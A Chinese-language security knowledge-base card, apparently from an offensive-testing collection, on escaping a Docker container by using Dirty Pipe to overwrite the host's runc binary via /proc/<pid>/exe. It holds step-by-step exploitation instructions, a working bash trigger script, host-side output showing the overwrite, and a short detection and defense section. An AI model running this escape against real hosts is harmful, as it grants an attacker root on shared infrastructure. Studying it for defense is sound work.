---
id: cloud-container-dirtypipe-runc-readonly-mount-binary-overwrite-escape
title: Dirty Pipe 绕过 runc 只读挂载修复：容器内经 /proc/<pid>/exe 覆写宿主 runc 二进制，下一次 docker exec 以宿主 root 执行 payload
type: scenario
domain: cloud
path: cloud/container
technique: dirtypipe-runc-readonly-bind-mount-host-binary-overwrite
aliases:
- Dirty Pipe runc 逃逸
- CVE-2022-0847 runc 容器逃逸
- 只读挂载绕过
- /proc/self/exe 覆写 runc
- docker exec 触发逃逸
tags:
- cloud
- container
- docker
- escape
- runc
- dirtypipe
- cve-2022-0847
- page-cache
- procfs
cve:
- CVE-2022-0847
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V784
  verified_at: '2026-11-14T20:41:10+08:00'
  notes: 已对照原文与图14-16核对：runc 修复由 memfd 克隆改为只读 bind mount（commit 截图）、exp 覆写 /proc/<runc pid>/exe 后宿主 md5 79207a7b…→004624cf…、xxd 头部 .hacked by happi（0x7f 保留）。原文实测止于 md5/文件头变化，'宿主 root 执行注入代码'为公开 PoC 的最终形态、未在原文直接验证；未设 affected_versions。
---

## 一句话结论

runc 为修复 CVE-2019-5736 改为把自身二进制以只读 bind mount 挂进容器，但只读挂载仍是同一文件的页缓存视图；容器内进程可从 `/proc/<runc pid>/exe` 拿到该二进制的只读 fd，用 Dirty Pipe（CVE-2022-0847）的 `splice()` + `write()` 直接改写页缓存、覆盖宿主机 runc 文件内容，下一次宿主执行 `docker exec`/`docker run` 时即以宿主 root 运行被注入的代码，完成容器逃逸（原文实测宿主 `/usr/sbin/runc` 的 md5 变化、文件头被写入 `.hacked by happi`）。

## 原理

- **runc 修复演进**：CVE-2019-5736 最初修复是把 `/proc/self/exe` 克隆到 memfd 再执行（避免容器直接拿到宿主 runc 的文件描述符）；随后开发者认为 memfd 克隆带来约 10M/次的内存开销、可能触发 OOM 或拖垮宿主内存，改为「对 runc 二进制做只读 bind mount 后再打开」（commit `nsenter: cloned_binary: try to ro-bind /proc/self/exe before copying`，v1.0.0-rc7）。
- **只读挂载方案留下的口子**：只读 bind mount 只保证「不能以写权限 open()」，并不阻止把该文件的页缓存页 `splice()` 进管道。Dirty Pipe 的合并写路径写的是 `pipe_buffer->page` 指向的页缓存页，`write()` 不检查文件/挂载的写权限，因此只读挂载完全不构成写屏障。
- **为什么能拿到 fd**：容器内 `/proc/self/exe` 或 `/proc/<宿主 runc 进程 pid>/exe` 指向宿主 runc 二进制；容器内进程可 `open(O_RDONLY)` 后 `splice()`，把 runc 的带码页挂进管道。
- **为什么是逃逸**：runc 由 dockerd 以宿主 root 执行。覆写后 runc 文件在页缓存中变成攻击者内容（如 shellcode 或脚本 shebang），宿主下一次 `docker exec`/`docker run` 加载 runc 时就会以 root 执行攻击者代码；原文演示把 exp 写入的字节改为 shellcode/标识，覆盖后宿主机 `md5sum /usr/sbin/runc` 变化、`xxd /usr/sbin/runc | head` 头部出现 `.hacked by happi`（首字节 0x7f 保留，符合 Dirty Pipe 首字节不可写）。
- **触发时序**：容器先把自身 `/bin/sh` 改写为 `#!/proc/self/exe` 并循环等待；宿主执行 `docker exec <容器> /bin/sh` 时，runc 进入容器执行该脚本，容器内 exp 据此定位 runc pid 并覆写 `/proc/<pid>/exe`。

## 触发条件

- 宿主机内核存在 CVE-2022-0847（Dirty Pipe）。
- 容器内可执行代码并运行 Dirty Pipe 利用程序；容器可修改自身 `/bin/sh`（或以入口点方式让 runc 在容器内执行）。
- 宿主侧会再次对该容器执行 `docker exec`（或随后任意 `docker run`/`docker exec`），使 runc 在容器内可见并被覆写。
- 仅限授权测试。

## 利用步骤

1. 容器内确认内核漏洞与 runc 可达：`ps axf` 观察 `/proc/self/exe` 进程，`cat /proc/version` 确认宿主内核版本。
2. 修改 Dirty Pipe exp：把覆写目标改为 `/proc/<runc_pid>/exe`，注入 shellcode 或标识字节，静态编译后放入容器。
3. 容器内准备触发器：`echo '#!/proc/self/exe' > /bin/sh`，运行等待脚本循环定位 runc pid 并执行 `/exp /proc/${runC_pid}/exe`。
4. 宿主侧执行 `docker exec -it <容器> /bin/sh`（模拟管理员进入容器），runc 在容器内出现，exp 立即覆写其页缓存。
5. 复查：宿主 `md5sum /usr/sbin/runc` 与覆盖前不一致、`xxd /usr/sbin/runc | head` 可见注入标识；下一次 docker 操作时宿主 root 执行被注入代码（公开 POC 的最终形态为宿主反弹 shell）。
6. 测试后重装/还原 runc 并清理容器内 `/bin/sh` 与 exp。

## PoC

```bash
#!/bin/bash
# 原文触发器：改写 /bin/sh 为 #!/proc/self/exe，循环等待并覆写 runc
echo '#!/proc/self/exe' > /bin/sh

echo "Waiting for runC to be executed in the container"

while true ; do
    runC_pid=""
    while [ -z "$runC_pid" ] ; do
        runC_pid=$(ps axf | grep /proc/self/exe | grep -v grep | awk '{print $1}')
    done
    /exp /proc/${runC_pid}/exe
done
```

```text
# 宿主侧覆盖前后对比（原文实测）
$ md5sum /usr/sbin/runc
79207a7bad86873c037f5c668c527381  /usr/sbin/runc
$ docker exec -it u1 /bin/sh          # 触发 runc 进入容器
$ md5sum /usr/sbin/runc
004624cff7d46ac6f5a20c6c23e30c52  /usr/sbin/runc
$ xxd /usr/sbin/runc | head
00000000: 7f68 6163 6b65 6420 6279 2068 6170 7069  .hacked by happi
```

## 变体与关联

- 与 [[cloud-container-runc-cve-2019-5736-overwrite-host-binary-escape]] 对比：最终目标同为宿主 runc 覆写，但该卡利用 runc 自身的 fd 处理缺陷（runc ≤1.0-rc6）；本卡针对已改为只读 bind mount 的 runc，用独立的内核漏洞 CVE-2022-0847 绕过只读语义，CVE、触发器与利用代码均不同，不是同一条链。
- 与 [[cloud-container-kernel-exploit-dirtycow-vdso-container-escape]] 同属「共享内核 → 内核漏洞逃逸」思路；Dirty Pipe 无需竞态、命中稳定。
- 变体：可覆写的对象不限于 runc——容器内可见/只读挂载的任意宿主 root 可执行文件或配置都可作为目标（如 sbin 下的运行时、宿主的 SUID 程序），同样用 `splice` + 合并写覆盖。
- 边界：依赖宿主内核存在 Dirty Pipe；页缓存写入不落盘，runc 磁盘文件本身与校验可能不变（运行时读才看到篡改），页回收后恢复；覆盖 runc 会破坏宿主全部容器操作，须在授权环境内测试并还原。

## 检测与防御

- **防御**：升级内核修复 CVE-2022-0847（这是本链的根）；使用 gVisor/Kata 等独立内核运行时隔离不可信容器；seccomp/AppArmor 限制容器对 `/proc/*/exe` 的访问与 `splice`/`write` 组合；限制谁能触发宿主侧 `docker exec`。
- **检测**：容器内 `/bin/sh` 内容为 `#!/proc/self/exe`；容器进程循环 `ps axf | grep /proc/self/exe` 或反复打开 `/proc/*/exe`；运行时二进制「读到的内容」与镜像/包管理器校验和不一致；宿主出现异常 root 反弹连接与不全的 docker 操作。
